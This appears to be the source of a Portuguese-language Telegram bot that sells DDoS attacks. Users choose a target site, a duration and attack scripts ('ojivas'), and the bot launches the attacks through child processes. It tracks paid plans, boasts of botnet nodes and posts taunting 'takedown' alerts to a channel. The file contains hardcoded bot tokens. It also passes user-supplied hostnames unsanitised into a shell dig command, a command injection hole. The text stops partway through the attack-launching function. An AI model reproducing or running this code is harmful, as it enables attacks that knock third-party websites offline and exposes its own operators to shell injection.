const { Telegraf, Markup } = require('telegraf');
const { spawn, exec } = require('child_process');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { createCanvas } = require('canvas');

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐍𝐅𝐈𝐆 ░▒▓█▇▅▃▂
const BOT_TOKEN = '8556952398:AAHBh-w92qF-28OrgGENRcvldlRMN11KRbQ';
const ADMIN_BOT_TOKEN = '8518145104:AAEm35zFbEgcDPW7rwx3m7vuR4bOgmz5XqM';
const ADMIN_ID = '6911829496';
const PROXY_FILE = 'proxy.txt';
const QUEDA_CHANNEL_ID = '-1003607776210'; // Canal de confirmação de queda

// ▂▃▅▇█▓▒░ 𝐒𝐓𝐎𝐑𝐀𝐆𝐄 ░▒▓█▇▅▃▂
const authorizedUsers = new Map();
const blockedTargets = new Set();
const attackSessions = new Map();
const activeAttacks = new Map();
const userAttacks = new Map();
const panelMessages = new Map();
const pendingUpdates = new Map();
const userCooldown = new Map();
const attackedTargets = new Map();

// ▂▃▅▇█▓▒░ 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 𝐒𝐓𝐎𝐑𝐀𝐆𝐄 ░▒▓█▇▅▃▂
const userCaptcha = new Map();
const CAPTCHA_INTERVAL = 24 * 60 * 60 * 1000; // 24 horas

// ▂▃▅▇█▓▒░ 𝐅𝐈𝐋𝐄𝐒 ░▒▓█▇▅▃▂
const USERS_FILE = 'usuarios_liberados.json';
const BLOCKED_FILE = 'alvos_bloqueados.json';
const STATS_FILE = 'stats.json';

// ▂▃▅▇█▓▒░ 𝐁𝐎𝐓𝐒 ░▒▓█▇▅▃▂
const bot = new Telegraf(BOT_TOKEN);
const adminBot = new Telegraf(ADMIN_BOT_TOKEN);

// ▂▃▅▇█▓▒░ 𝐋𝐈𝐌𝐈𝐓𝐒 ░▒▓█▇▅▃▂
const GLOBAL_MAX_RPS = 9999;
const GLOBAL_MAX_THREADS = 9999;
const GLOBAL_MAX_TIME = 999999;
const UPDATE_INTERVAL = 1500;
const FREE_COOLDOWN = 200; // 200 segundos

// ▂▃▅▇█▓▒░ 𝐕𝐀𝐋𝐎𝐑𝐄𝐒 𝐅𝐈𝐗𝐎𝐒 ░▒▓█▇▅▃▂
const FIXED_RPS = 6;
const FIXED_THREADS = 2;

// ▂▃▅▇█▓▒░ 𝐌𝐄𝐍𝐒𝐀𝐆𝐄𝐍𝐒 𝐃𝐄 𝐙𝐎𝐌𝐁𝐀𝐑𝐈𝐀 ░▒▓█▇▅▃▂
const ZOMBARIA_MESSAGES = [
    "🗣️ \"Mais um alvo neutralizado com sucesso.\"",
    "🗣️ \"O alvo não resistiu ao nosso poder de fogo.\"",
    "🗣️ \"Inimigo abatido. Missão cumprida.\"",
    "🗣️ \"Derrubado como um castelo de cartas.\"",
    "🗣️ \"O silêncio no servidor inimigo é ensurdecedor.\"",
    "🗣️ \"Alvo eliminado. Que venha o próximo.\"",
    "🗣️ \"A bandeira branca foi hasteada. Alvo offline.\"",
    "🗣️ \"Mais uma vítima do arsenal C3 NUCLEAR.\"",
    "🗣️ \"O servidor deles foi de arrasta pra cima.\"",
    "🗣️ \"404 - Site não encontrado. Literalmente.\"",
    "🗣️ \"proteção deles era tudo ilusão, álvo abatido.\"",
    "🗣️ \"Cpuzinha foi toda fudida, ram super carregadas, caixa fechado.\"" 
];

// ▂▃▅▇█▓▒░ 𝐄𝐒𝐓𝐀𝐓𝐈𝐒𝐓𝐈𝐂𝐀𝐒 𝐆𝐋𝐎𝐁𝐀𝐈𝐒 ░▒▓█▇▅▃▂
let globalStats = {
    totalQuedas: 11843,
    nodesAtivos: 334
};

// ▂▃▅▇█▓▒░ 𝐎𝐉𝐈𝐕𝐀𝐒 ░▒▓█▇▅▃▂
const OJIVAS = {
    '🔥 C3': { script: 'c3.js', emoji: '🔥', nome: 'C3', banner: '⚡ C3-NUCLEAR-1.0 ⚡' },
    '💀 H2': { script: 'c4.js', emoji: '💀', nome: 'H2', banner: '💀 H2-HYBRID-2.0 💀' },
    '⚡ KILL': { script: 'gpzkill.js', emoji: '⚡', nome: 'KILL', banner: '⚡ GPZ-KILL-1.1.1.1 ⚡' },
    '🌀 WX': { script: 'gpzwx.js', emoji: '🌀', nome: 'WX', banner: '🌀 GPZ-WX-2.0.1 🌀' }
};

// ▂▃▅▇█▓▒░ 𝐋𝐎𝐀𝐃 𝐃𝐀𝐓𝐀 ░▒▓█▇▅▃▂
function loadData() {
    try {
        if (fs.existsSync(USERS_FILE)) {
            const users = JSON.parse(fs.readFileSync(USERS_FILE, 'utf8'));
            Object.entries(users).forEach(([id, data]) => {
                authorizedUsers.set(id, { ...data, currentAttacks: data.currentAttacks || 0 });
            });
            console.log(`✅ ${authorizedUsers.size} USERS CARREGADOS`);
        }
        if (fs.existsSync(BLOCKED_FILE)) {
            const targets = JSON.parse(fs.readFileSync(BLOCKED_FILE, 'utf8'));
            targets.forEach(t => blockedTargets.add(t));
            console.log(`🚫 ${blockedTargets.size} ALVOS BLOQUEADOS`);
        }
        if (fs.existsSync(STATS_FILE)) {
            globalStats = JSON.parse(fs.readFileSync(STATS_FILE, 'utf8'));
        }
    } catch(e) { console.error('ERRO AO CARREGAR:', e); }
}

function saveUsers() {
    const users = {};
    authorizedUsers.forEach((v, k) => { users[k] = v; });
    fs.writeFileSync(USERS_FILE, JSON.stringify(users, null, 2));
}

function saveBlocked() {
    fs.writeFileSync(BLOCKED_FILE, JSON.stringify([...blockedTargets], null, 2));
}

function saveStats() {
    fs.writeFileSync(STATS_FILE, JSON.stringify(globalStats, null, 2));
}

loadData();

// ▂▃▅▇█▓▒░ 𝐀𝐃𝐌 𝐃𝐄𝐅𝐀𝐔𝐋𝐓 ░▒▓█▇▅▃▂
if (!authorizedUsers.has(ADMIN_ID)) {
    authorizedUsers.set(ADMIN_ID, { 
        limit: 999, currentAttacks: 0, maxTime: GLOBAL_MAX_TIME,
        maxRps: GLOBAL_MAX_RPS, maxThreads: GLOBAL_MAX_THREADS, simultaneousLimit: 999,
        patente: 'ELITE', plano: 'MENSAL', vip: true
    });
    saveUsers();
}

// ▂▃▅▇█▓▒░ 𝐆𝐄𝐑𝐀𝐑 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 ░▒▓█▇▅▃▂
function generateCaptcha() {
    const code = Math.floor(1000 + Math.random() * 9000).toString();
    const canvas = createCanvas(400, 120);
    const ctx = canvas.getContext('2d');
    
    ctx.fillStyle = '#0a0a0a';
    ctx.fillRect(0, 0, 400, 120);
    
    ctx.strokeStyle = '#00ff00';
    ctx.lineWidth = 3;
    ctx.strokeRect(3, 3, 394, 114);
    
    ctx.font = 'bold 20px "Courier New", monospace';
    ctx.fillStyle = '#00ff00';
    ctx.textAlign = 'left';
    ctx.fillText('> CÓDIGO:', 20, 40);
    
    ctx.font = 'bold 55px "Courier New", monospace';
    ctx.fillStyle = '#00ff00';
    ctx.textAlign = 'center';
    ctx.textBaseline = 'middle';
    
    const digits = code.split('');
    for (let i = 0; i < digits.length; i++) {
        const offsetY = Math.random() * 6 - 3;
        const offsetX = Math.random() * 4 - 2;
        ctx.fillText(digits[i], 140 + (i * 55) + offsetX, 75 + offsetY);
    }
    
    for (let i = 0; i < 8; i++) {
        ctx.strokeStyle = '#00ff0033';
        ctx.beginPath();
        ctx.moveTo(0, i * 15);
        ctx.lineTo(400, i * 15);
        ctx.stroke();
    }
    
    return { code, buffer: canvas.toBuffer() };
}

// ▂▃▅▇█▓▒░ 𝐌𝐎𝐒𝐓𝐑𝐀𝐑 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 ░▒▓█▇▅▃▂
async function showCaptcha(ctx, userId) {
    const { code, buffer } = generateCaptcha();
    
    userCaptcha.set(userId, { 
        code, 
        expires: Date.now() + 300000,
        verified: false,
        lastCheck: Date.now(),
        userInput: ''
    });
    
    const allButtons = [];
    const codeDigits = code.split('');
    
    codeDigits.forEach(d => allButtons.push(d));
    
    while (allButtons.length < 8) {
        const randomDigit = Math.floor(Math.random() * 10).toString();
        if (!allButtons.includes(randomDigit)) {
            allButtons.push(randomDigit);
        }
    }
    
    for (let i = allButtons.length - 1; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        [allButtons[i], allButtons[j]] = [allButtons[j], allButtons[i]];
    }
    
    const buttons = [];
    for (let i = 0; i < 4; i++) {
        const row = [];
        row.push(Markup.button.callback(allButtons[i * 2], `captcha_${userId}_${allButtons[i * 2]}`));
        row.push(Markup.button.callback(allButtons[i * 2 + 1], `captcha_${userId}_${allButtons[i * 2 + 1]}`));
        buttons.push(row);
    }
    
    buttons.push([Markup.button.callback('🔄 GERAR NOVO CÓDIGO', `newcaptcha_${userId}`)]);
    
    await ctx.replyWithPhoto(
        { source: buffer },
        {
            caption: 
                `🔐 *SISTEMA ANTI-ROBÔ - C3 NUCLEAR*\n\n` +
                `❖ ── ✦ ── DIGITE O CÓDIGO DE 4 DÍGITOS ── ✦ ── ❖\n` +
                `│ Clique nos botões abaixo para formar\n` +
                `│ o código exibido na imagem.\n` +
                `❖ ────────────────────────────────────────── ❖`,
            parse_mode: 'Markdown',
            ...Markup.inlineKeyboard(buttons)
        }
    );
}

// ▂▃▅▇█▓▒░ 𝐄𝐍𝐕𝐈𝐀𝐑 𝐌𝐄𝐍𝐔 𝐏𝐑𝐈𝐍𝐂𝐈𝐏𝐀𝐋 ░▒▓█▇▅▃▂
async function sendMainMenu(ctx, userId) {
    const firstName = ctx.from.first_name || 'Operador';
    const user = authorizedUsers.get(userId) || { patente: 'PADRÃO', plano: 'GRATUITO' };
    
    const message = 
        `❖ ── ✦ ── C3-WX C3-NUCLEO V10.3 ── ✦ ── ❖\n` +
        `│ 👤 Operador: ${firstName}#GPZC3\n` +
        `│ 💠 Patente: 💎 ${user.patente} (${user.plano})\n` +
        `│ 🆔 ID de Acesso: ${userId}\n` +
        `┠ ── ✦ ── DADOS DA BOTNET GLOBAL ── ✦ ──\n` +
        `│ 🟢 Status: ONLINE & ARMADO\n` +
        `│ 🧟‍♂️ Nodes Ativos: ${globalStats.nodesAtivos}\n` +
        `│ 💥 Quedas: ${globalStats.totalQuedas} EXECUTADAS\n` +
        `┠ ── ✦ ── SISTEMA DE COMANDOS ── ✦ ──\n` +
        `│ 🚀 /attack - Iniciar Ofensiva\n` +
        `│ 💳 /comprar - Adquirir Poder VIP\n` +
        `│ 🛡️ /check - Verificar lista de Proxies\n` +
        `│ 🏆 /rank | 📈 /status | 🕵️ /me\n` +
        `❖ ────────────────────────────────────── ❖`;
    
    await ctx.reply(message, { parse_mode: 'Markdown' });
}

// ▂▃▅▇█▓▒░ 𝐄𝐍𝐕𝐈𝐀𝐑 𝐋𝐎𝐆 𝐏𝐀𝐑𝐀 𝐎 𝐀𝐃𝐌 𝐁𝐎𝐓 ░▒▓█▇▅▃▂
async function sendLogToAdmin(message) {
    try {
        await adminBot.telegram.sendMessage(ADMIN_ID, message, { parse_mode: 'Markdown' });
    } catch(e) {
        console.error('Erro ao enviar log para ADMIN:', e.message);
    }
}

// ▂▃▅▇█▓▒░ 𝐄𝐍𝐕𝐈𝐀𝐑 𝐀𝐋𝐄𝐑𝐓𝐀 𝐃𝐄 𝐐𝐔𝐄𝐃𝐀 𝐏𝐀𝐑𝐀 𝐎 𝐂𝐀𝐍𝐀𝐋 ░▒▓█▇▅▃▂
async function sendDropAlert(attack, dropTime) {
    const zombaria = ZOMBARIA_MESSAGES[Math.floor(Math.random() * ZOMBARIA_MESSAGES.length)];
    
    const message = 
        `🏴‍☠️ OJIVA ${attack.method} CONFIRMA QUEDA\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `${zombaria}\n\n` +
        `🎯 Alvo Derrubado: ${attack.target}\n` +
        `⏱️ Time to Drop: ${dropTime}s\n` +
        `⏳ Duração Total: ${attack.time}s\n` +
        `⚙️ OGIVA C3: ${attack.method}\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `🧵 Threads: ${FIXED_THREADS} | 💥 Rate: ${FIXED_RPS}`;
    
    try {
        await bot.telegram.sendMessage(QUEDA_CHANNEL_ID, message);
    } catch(e) {
        console.error('Erro ao enviar alerta de queda:', e.message);
    }
}

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐬𝐭𝐚𝐫𝐭 ░▒▓█▇▅▃▂
bot.start(async (ctx) => {
    const userId = ctx.from.id.toString();
    const now = Date.now();
    
    const captchaData = userCaptcha.get(userId);
    
    // Verificar se precisa de captcha
    if (!captchaData || !captchaData.verified || (now - captchaData.lastCheck) > CAPTCHA_INTERVAL) {
        // Mostrar captcha e NÃO enviar menu ainda
        await showCaptcha(ctx, userId);
    } else {
        // Já está verificado, enviar menu diretamente
        await sendMainMenu(ctx, userId);
    }
});

// ▂▃▅▇█▓▒░ 𝐇𝐀𝐍𝐃𝐋𝐄𝐑 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 ░▒▓█▇▅▃▂
bot.action(/captcha_(.+)_(.+)/, async (ctx) => {
    const userId = ctx.match[1];
    const digit = ctx.match[2];
    
    if (ctx.from.id.toString() !== userId) {
        return ctx.answerCbQuery('❌ Não é para você!', { show_alert: true });
    }
    
    const captchaData = userCaptcha.get(userId);
    if (!captchaData) {
        return ctx.answerCbQuery('Sessão expirada! Use /start', { show_alert: true });
    }
    
    if (!captchaData.userInput) captchaData.userInput = '';
    captchaData.userInput += digit;
    
    if (captchaData.userInput.length === 4) {
        if (captchaData.userInput === captchaData.code) {
            captchaData.verified = true;
            captchaData.lastCheck = Date.now();
            userCaptcha.set(userId, captchaData);
            
            await ctx.deleteMessage().catch(() => {});
            
            // Mensagem de sucesso
            await ctx.reply(
                `✅ *SISTEMA ANTI ROBÔ RESOLVIDO*\n\n` +
                `❖ ── ✦ ── DE /start NOVAMENTE ── ✦ ── ❖`,
                { parse_mode: 'Markdown' }
            );
            await ctx.answerCbQuery('✅ Aprovado!');
        } else {
            captchaData.userInput = '';
            userCaptcha.set(userId, captchaData);
            await ctx.answerCbQuery('❌ Código incorreto! Tente novamente.', { show_alert: true });
        }
    } else {
        userCaptcha.set(userId, captchaData);
        await ctx.answerCbQuery(`✅ ${captchaData.userInput}/4 digitado`);
    }
});

// ▂▃▅▇█▓▒░ 𝐍𝐎𝐕𝐎 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 ░▒▓█▇▅▃▂
bot.action(/newcaptcha_(.+)/, async (ctx) => {
    const userId = ctx.match[1];
    
    if (ctx.from.id.toString() !== userId) {
        return ctx.answerCbQuery('❌ Não é para você!', { show_alert: true });
    }
    
    await ctx.deleteMessage().catch(() => {});
    await showCaptcha(ctx, userId);
    await ctx.answerCbQuery('🔄 Novo código gerado!');
});

// ▂▃▅▇█▓▒░ 𝐕𝐄𝐑𝐈𝐅𝐈𝐂𝐀𝐑 𝐒𝐓𝐀𝐓𝐔𝐒 𝐃𝐎 𝐒𝐈𝐓𝐄 ░▒▓█▇▅▃▂
function checkSiteStatus(target) {
    return new Promise((resolve) => {
        const url = target.startsWith('https') ? target : `https://${target}`;
        const startTime = Date.now();
        
        const req = https.request(url, { 
            method: 'HEAD', 
            timeout: 5000,
            rejectUnauthorized: false
        }, (res) => {
            const ping = Date.now() - startTime;
            let status = '🟢 ONLINE';
            if (ping > 500) status = '🟡 LENTO';
            resolve({ online: true, ping, status, statusCode: res.statusCode });
        });
        
        req.on('error', () => {
            resolve({ online: false, ping: 9999, status: '🔴 OFFLINE' });
        });
        
        req.on('timeout', () => {
            req.destroy();
            resolve({ online: false, ping: 9999, status: '🔴 OFFLINE' });
        });
        
        req.end();
    });
}

// ▂▃▅▇█▓▒░ 𝐑𝐄𝐒𝐎𝐋𝐕𝐄𝐑 𝐈𝐏 ░▒▓█▇▅▃▂
function resolveIP(host) {
    return new Promise((resolve) => {
        const hostname = host.replace(/^https?:\/\//, '').split('/')[0];
        exec(`dig +short ${hostname} | head -1`, (error, stdout) => {
            if (error || !stdout.trim()) {
                resolve('N/A');
            } else {
                resolve(stdout.trim());
            }
        });
    });
}

// ▂▃▅▇█▓▒░ 𝐍𝐎𝐑𝐌𝐀𝐋𝐈𝐙𝐀𝐑 𝐔𝐑𝐋 ░▒▓█▇▅▃▂
function normalizeUrl(target) {
    let url = target.trim();
    if (!url.startsWith('http://') && !url.startsWith('https://')) {
        url = 'https://' + url;
    }
    return url;
}

// ▂▃▅▇█▓▒░ 𝐄𝐗𝐓𝐑𝐀𝐈𝐑 𝐇𝐎𝐒𝐓 ░▒▓█▇▅▃▂
function extractHost(target) {
    let host = target.trim().toLowerCase();
    host = host.replace(/^https?:\/\//, '');
    if (host.includes('/')) host = host.split('/')[0];
    return host;
}

// ▂▃▅▇█▓▒░ 𝐕𝐄𝐑𝐈𝐅𝐈𝐂𝐀𝐑 𝐇𝐓𝐓𝐏𝐒 ░▒▓█▇▅▃▂
function checkHttps(target) {
    return new Promise((resolve) => {
        const url = target.startsWith('https') ? target : `https://${extractHost(target)}`;
        
        const req = https.request(url, { 
            method: 'HEAD', 
            timeout: 5000,
            rejectUnauthorized: false
        }, (res) => {
            resolve({ valid: true, statusCode: res.statusCode });
        });
        
        req.on('error', () => {
            resolve({ valid: false });
        });
        
        req.on('timeout', () => {
            req.destroy();
            resolve({ valid: false });
        });
        
        req.end();
    });
}

// ▂▃▅▇█▓▒░ 𝐌𝐀𝐓𝐀𝐑 𝐏𝐑𝐎𝐂𝐄𝐒𝐒𝐎 ░▒▓█▇▅▃▂
function killProcessTree(pid) {
    try {
        if (process.platform === 'win32') {
            spawn('taskkill', ['/pid', pid, '/f', '/t']);
        } else {
            process.kill(-pid, 'SIGKILL');
        }
    } catch(e) {}
}

// ▂▃▅▇█▓▒░ 𝐏𝐀𝐑𝐀𝐑 𝐀𝐓𝐀𝐐𝐔𝐄 ░▒▓█▇▅▃▂
function stopSpecificAttack(attackId) {
    const attack = activeAttacks.get(attackId);
    if (!attack) return false;
    if (attack.status !== '🟡 EXECUTANDO') return false;
    
    if (attack.timerTimeout) clearTimeout(attack.timerTimeout);
    if (attack.statusInterval) clearInterval(attack.statusInterval);
    
    if (attack.processes) {
        attack.processes.forEach(p => {
            try { killProcessTree(p.pid); } catch(e) {}
        });
    }
    
    attack.status = '⏹️ PARADO';
    
    const user = authorizedUsers.get(attack.userId);
    if (user) {
        user.currentAttacks = Math.max(0, user.currentAttacks - attack.simultaneous);
        saveUsers();
    }
    
    const userTargets = attackedTargets.get(attack.userId);
    if (userTargets) {
        userTargets.delete(attack.target);
    }
    
    const userAttackSet = userAttacks.get(attack.userId);
    if (userAttackSet) userAttackSet.delete(attackId);
    
    if (pendingUpdates.has(attackId)) {
        clearTimeout(pendingUpdates.get(attackId));
        pendingUpdates.delete(attackId);
    }
    
    return true;
}

function stopAllUserAttacks(userId) {
    const userAttackSet = userAttacks.get(userId);
    if (!userAttackSet) return 0;
    
    let stopped = 0;
    for (const attackId of userAttackSet) {
        if (stopSpecificAttack(attackId)) stopped++;
    }
    
    attackedTargets.delete(userId);
    return stopped;
}

// ▂▃▅▇█▓▒░ 𝐀𝐆𝐄𝐍𝐃𝐀𝐑 𝐀𝐓𝐔𝐀𝐋𝐈𝐙𝐀𝐂𝐀𝐎 ░▒▓█▇▅▃▂
function schedulePanelUpdate(attackId) {
    if (pendingUpdates.has(attackId)) return;
    
    pendingUpdates.set(attackId, setTimeout(() => {
        updatePanel(attackId);
        pendingUpdates.delete(attackId);
    }, UPDATE_INTERVAL));
}

// ▂▃▅▇█▓▒░ 𝐀𝐓𝐔𝐀𝐋𝐈𝐙𝐀𝐑 𝐏𝐀𝐈𝐍𝐄𝐋 ░▒▓█▇▅▃▂
async function updatePanel(attackId) {
    const attack = activeAttacks.get(attackId);
    if (!attack) return;
    
    const panel = panelMessages.get(attackId);
    if (!panel) return;
    
    const elapsed = Math.floor((Date.now() - attack.startTime) / 1000);
    const remaining = Math.max(0, attack.time - elapsed);
    const percent = Math.min(100, Math.floor((elapsed / attack.time) * 100));
    const barLen = 15;
    const filled = Math.floor((percent / 100) * barLen);
    const bar = '█'.repeat(filled) + '░'.repeat(barLen - filled);
    
    if (attack.status !== '🟡 EXECUTANDO' || elapsed >= attack.time) {
        globalStats.totalQuedas++;
        saveStats();
        
        const userTargets = attackedTargets.get(attack.userId);
        if (userTargets) {
            userTargets.delete(attack.target);
        }
        
        const finalStatus = attack.status === '⏹️ PARADO' ? '⏹️ ABORTADO' : '✅ FINALIZADA';
        const statusPos = attack.finalStatus || '🟢 ONLINE';
        
        try {
            await bot.telegram.editMessageText(
                panel.chatId, panel.msgId, null,
                `❖ ── ✦ ── OPERAÇÃO FINALIZADA ── ✦ ── ❖\n` +
                `│ 🎯 Alvo Atingido: ${attack.target}\n` +
                `│ 📡 Status Pós-Ataque: ${statusPos}\n` +
                `│ 🚀 Ogiva: ${attack.method}\n` +
                `│ ⏱️ Duração Total: ${elapsed}s\n` +
                `│ 🔄 Ataques Simultâneos: ${attack.simultaneous}\n` +
                `❖ ────────────────────────────────────── ❖`,
                { parse_mode: 'Markdown' }
            ).catch(() => {});
        } catch(e) {}
        
        panelMessages.delete(attackId);
        activeAttacks.delete(attackId);
        return;
    }
    
    try {
        const message = 
            `❖ ── ✦ ── MONITOR DE ANIQUILAÇÃO ── ✦ ── ❖\n` +
            `│ 🎯 Alvo: ${attack.target}\n` +
            `│ 📡 Status: ${attack.siteStatus || '🟢 ONLINE'}\n` +
            `│ 🚀 Ogiva: ${attack.method}\n` +
            `│ 🔄 Coins Simultâneos: ${attack.simultaneous}\n` +
            `│ ⚡ RPS: ${FIXED_RPS} | 🧵 Threads: ${FIXED_THREADS}\n` +
            `│ ⏳ Restam: ${remaining}s ativos\n` +
            `┠ ──────────────────────────────────────\n` +
            `│ 📉 Progresso: [ ${bar} ] ${percent}%\n` +
            `❖ ────────────────────────────────────── ❖`;
        
        await bot.telegram.editMessageText(
            panel.chatId, panel.msgId, null,
            message,
            { 
                parse_mode: 'Markdown', 
                ...Markup.inlineKeyboard([
                    [Markup.button.callback('🛑 ABORTAR INJEÇÃO', `stop_attack_${attackId}`)]
                ]) 
            }
        ).catch(() => {});
        
        if (attack.status === '🟡 EXECUTANDO') {
            setTimeout(() => schedulePanelUpdate(attackId), UPDATE_INTERVAL);
        }
    } catch(e) {}
}

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐚𝐭𝐭𝐚𝐜𝐤 ░▒▓█▇▅▃▂
bot.command('attack', async (ctx) => {
    const userId = ctx.from.id.toString();
    const now = Date.now();
    
    const captchaData = userCaptcha.get(userId);
    
    if (userId !== ADMIN_ID) {
        if (!captchaData || !captchaData.verified || (now - captchaData.lastCheck) > CAPTCHA_INTERVAL) {
            await showCaptcha(ctx, userId);
            return;
        }
    }
    
    const user = authorizedUsers.get(userId);
    if (!user) return ctx.reply('❌ OPERADOR NEGADO');
    
    if (!user.vip) {
        const cooldownUntil = userCooldown.get(userId);
        if (cooldownUntil && now < cooldownUntil) {
            const remaining = Math.ceil((cooldownUntil - now) / 1000);
            return ctx.reply(
                `❖ ── ✦ ── TUBULAÇÕES CARREGADAS ── ✦ ── ❖\n` +
                `│ ⏳ AGUARDE O RESFRIAMENTO: ${remaining}s\n` +
                `❖ ────────────────────────────────────────── ❖`,
                { parse_mode: 'Markdown' }
            );
        }
    }
    
    const args = ctx.message.text.split(' ');
    if (args.length < 4) {
        return ctx.reply(
            `💡 *Modo de Uso:*\n` +
            `/attack dominio.com [tempo] [simultaneos]\n\n` +
            `📌 Ex: /attack https://site.com 120 2\n` +
            `⚡ RPS: ${FIXED_RPS} | 🧵 Threads: ${FIXED_THREADS} (FIXOS)`,
            { parse_mode: 'Markdown' }
        );
    }
    
    let target = args[1];
    const time = parseInt(args[2]);
    const sim = parseInt(args[3]);
    
    target = normalizeUrl(target);
    
    const httpsCheck = await checkHttps(target);
    if (!httpsCheck.valid) {
        return ctx.reply(
            `❌ *ALVO INVÁLIDO*\n` +
            `Verifique se contém https:// ou se o site existe.`,
            { parse_mode: 'Markdown' }
        );
    }
    
    const host = extractHost(target);
    if (blockedTargets.has(host)) {
        return ctx.reply(`🚫 ALVO EMITIDO NA BLAKLIST: ${target}`);
    }
    
    const userTargets = attackedTargets.get(userId);
    if (userTargets && userTargets.has(target)) {
        const msg = await ctx.reply(
            `❖ ── ✦ ── ALVO JÁ ESTÁ SENDO INFECTADO ── ✦ ── ❖\n` +
            `│ 🎯 ${target}\n` +
            `❖ ────────────────────────────────────────── ❖`,
            { parse_mode: 'Markdown' }
        );
        setTimeout(() => ctx.deleteMessage(msg.message_id).catch(() => {}), 6000);
        return;
    }
    
    if (time > user.maxTime) return ctx.reply(`❌ TEMPO MÁXIMO: ${user.maxTime}s`);
    if (sim > user.simultaneousLimit) return ctx.reply(`❌ MÁXIMO ${user.simultaneousLimit} SIMULTÂNEOS`);
    
    const ip = await resolveIP(target);
    
    attackSessions.set(userId, { target, time, sim, ip });
    
    const menu = Markup.inlineKeyboard([
        [Markup.button.callback('🔥 C3-NUCLEAR-1.0', `ojiva_c3_${userId}`)],
        [Markup.button.callback('💀 H2-HYBRID-2.0', `ojiva_h2_${userId}`)],
        [Markup.button.callback('⚡ GPZ-KILL-1.1.1.1', `ojiva_kill_${userId}`)],
        [Markup.button.callback('🌀 GPZ-WX-2.0.1', `ojiva_wx_${userId}`)],
        [Markup.button.callback('❌ CANCELAR OPERAÇÃO', `cancel_${userId}`)]
    ]);
    
    await ctx.reply(
        `❖ ── ✦ ── SISTEMA DE MIRA TRAVADO ── ✦ ── ❖\n` +
        `│ 🌐 Host Alvo: ${target}\n` +
        `│ 📡 Endereço IP: ${ip}\n` +
        `│ ⏱️ Duração: ${time}s\n` +
        `│ 🔄 Coins Simultâneos: ${sim}\n` +
        `│ ⚡ RPS: ${FIXED_RPS} | 🧵 Threads: ${FIXED_THREADS}\n` +
        `┠ ──────────────────────────────────────\n` +
        `│ Selecione o payload de destruição:\n` +
        `❖ ────────────────────────────────────── ❖`,
        { parse_mode: 'Markdown', ...menu }
    );
});

// ▂▃▅▇█▓▒░ 𝐇𝐀𝐍𝐃𝐋𝐄𝐑𝐒 𝐎𝐉𝐈𝐕𝐀𝐒 ░▒▓█▇▅▃▂
bot.action(/ojiva_(.+)_(.+)/, async (ctx) => {
    const ojiva = ctx.match[1];
    const userId = ctx.match[2];
    
    try { await ctx.answerCbQuery().catch(() => {}); } catch(e) {}
    
    if (ctx.from.id.toString() !== userId) return;
    
    const session = attackSessions.get(userId);
    if (!session) {
        try { await ctx.editMessageText('⚠️ SESSAO EXPIRADA').catch(() => {}); } catch(e) {}
        return;
    }
    
    const ojivaConfig = {
        c3: { nome: 'C3', script: 'c3.js', banner: '⚡ C3-NUCLEAR-1.0 ⚡' },
        h2: { nome: 'H2', script: 'c4.js', banner: '💀 H2-HYBRID-2.0 💀' },
        kill: { nome: 'KILL', script: 'gpzkill.js', banner: '⚡ GPZ-KILL-1.1.1.1 ⚡' },
        wx: { nome: 'WX', script: 'gpzwx.js', banner: '🌀 GPZ-WX-2.0.1 🌀' }
    }[ojiva];
    
    if (!ojivaConfig) return;
    
    try { await ctx.deleteMessage().catch(() => {}); } catch(e) {}
    
    const loadingMsg = await ctx.reply(
        `❖ ── ✦ ── OJIVA CARREGANDO... ── ✦ ── ❖`,
        { parse_mode: 'Markdown' }
    );
    
    setTimeout(() => ctx.deleteMessage(loadingMsg.message_id).catch(() => {}), 2000);
    
    await iniciarAtaques(ctx, userId, session, ojivaConfig);
    attackSessions.delete(userId);
});

bot.action(/cancel_(.+)/, async (ctx) => {
    const userId = ctx.match[1];
    attackSessions.delete(userId);
    try { await ctx.answerCbQuery().catch(() => {}); } catch(e) {}
    await ctx.editMessageText('❌ *OPERAÇÃO CANCELADA*', { parse_mode: 'Markdown' }).catch(() => {});
});

// ▂▃▅▇█▓▒░ 𝐇𝐀𝐍𝐃𝐋𝐄𝐑 𝐒𝐓𝐎𝐏 ░▒▓█▇▅▃▂
bot.action(/stop_attack_(.+)/, async (ctx) => {
    const attackId = parseInt(ctx.match[1]);
    
    try { await ctx.answerCbQuery('🛑 Abortando...').catch(() => {}); } catch(e) {}
    
    const attack = activeAttacks.get(attackId);
    if (!attack) {
        return ctx.editMessageText('❌ ATAQUE NAO ENCONTRADO', { parse_mode: 'Markdown' }).catch(() => {});
    }
    
    if (ctx.from.id.toString() !== attack.userId && ctx.from.id.toString() !== ADMIN_ID) return;
    
    if (stopSpecificAttack(attackId)) {
        try {
            await ctx.editMessageText(
                `❖ ── ✦ ── OPERAÇÃO ABORTADA ── ✦ ── ❖\n` +
                `│ 🎯 Alvo: ${attack.target}\n` +
                `│ 🚀 Ojiva: ${attack.method}\n` +
                `│ ⏱️ Duração: ${Math.floor((Date.now() - attack.startTime) / 1000)}s\n` +
                `❖ ────────────────────────────────────── ❖`,
                { parse_mode: 'Markdown' }
            ).catch(() => {});
        } catch(e) {}
        panelMessages.delete(attackId);
    }
});

// ▂▃▅▇█▓▒░ 𝐈𝐍𝐈𝐂𝐈𝐀𝐑 𝐀𝐓𝐀𝐐𝐔𝐄𝐒 ░▒▓█▇▅▃▂
async function iniciarAtaques(ctx, userId, session, ojiva) {
    const { target, time, sim } = session;
    
    const user = authorizedUsers.get(userId);
    
    const scriptPath = path.resolve(ojiva.script);
    if (!fs.existsSync(scriptPath)) {
        return ctx.reply(`❌ SCRIPT \`${ojiva.script}\` NAO ENCONTRADO`);
    }
    
    user.currentAttacks += sim;
    saveUsers();
    
    if (!attackedTargets.has(userId)) {
        attackedTargets.set(userId, new Set());
    }
    attackedTargets.get(userId).add(target);
    
